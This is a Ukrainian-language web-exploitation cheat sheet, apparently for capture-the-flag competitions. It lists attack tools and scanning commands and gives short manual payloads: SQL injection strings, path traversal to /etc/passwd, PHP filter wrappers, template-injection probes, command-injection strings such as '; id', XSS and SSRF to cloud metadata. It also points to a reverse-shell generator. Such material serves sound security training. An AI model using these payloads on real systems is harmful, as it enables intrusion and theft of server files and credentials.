# 🌐 WEB

## Інструменти (локально)

| Інструмент | Для чого |
|---|---|
| **Burp Suite** | перехоплення й модифікація HTTP (Proxy → Intercept; Repeater для ручної зміни) |
| **ffuf / gobuster / feroxbuster** | перебір прихованих директорій і файлів |
| **Arjun** | пошук прихованих GET/POST-параметрів |
| **sqlmap** | автоматична SQL-ін'єкція (`--batch --dbs` / `--forms --dump`) |
| **nuclei / nikto** | відомі вразливості й мисконфіги |
| **dalfox** | XSS |
| **commix** | командні ін'єкції |
| **sstimap** | SSTI |
| **jwt_tool** | аналіз і атаки на JWT-токени |

## Типова послідовність

```bash
# 1. розвідка контенту
ffuf -u http://TARGET/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403
gobuster dir -u http://TARGET -w wordlist.txt -x php,txt,html

# 2. приховані параметри
arjun -u http://TARGET/page

# 3. автоматика по знайденій точці
sqlmap -u 'http://TARGET/item?id=1' --batch --dbs
dalfox url 'http://TARGET/search?q=FUZZ'
```

## Вектори руками (найчастіше дають прапор)

- **SQLi** — `' OR 1=1-- -`, UNION-витяг, далі `sqlmap --dump`.
- **LFI** — `?page=../../../../etc/passwd`, `php://filter/convert.base64-encode/resource=index.php`.
- **LFI → RCE** — log poisoning, `php://input`, wrappers.
- **SSTI** — `{{7*7}}` → якщо `49`, далі payload під рушій (Jinja2/Twig) → RCE.
- **Command injection** — `; id`, `| id`, `$(id)`, або `id` в зворотних лапках.
- **XSS** — reflected `"><script>…`, шукай де вхід вертається в HTML.
- **XXE** — зовнішня сутність читає файли сервера через XML.
- **SSRF** — змусити сервер стукати на внутрішні адреси (`http://127.0.0.1`, метадані хмари).

## Сайти-довідники

- **HackTricks** — book.hacktricks.xyz **(онлайн)** — покрокові методики під кожну вразливість.
- **PayloadsAllTheThings** — github.com/swisskyrepo/PayloadsAllTheThings **(онлайн)** — база payload-ів.
- **PortSwigger Web Security Academy** — portswigger.net/web-security **(онлайн)**.
- **OWASP Cheat Sheets** — cheatsheetseries.owasp.org **(онлайн)**.
- **revshells.com** **(онлайн)** — генератор реверс-шелів.
- **GTFOBins** — gtfobins.github.io **(онлайн)** — вихід у шелл через дозволені бінарники.

> **Офлайн-порада:** збережи HTML HackTricks / PayloadsAllTheThings / GTFOBins наперед — на майданчику
> без інтернету вони не відкриються.
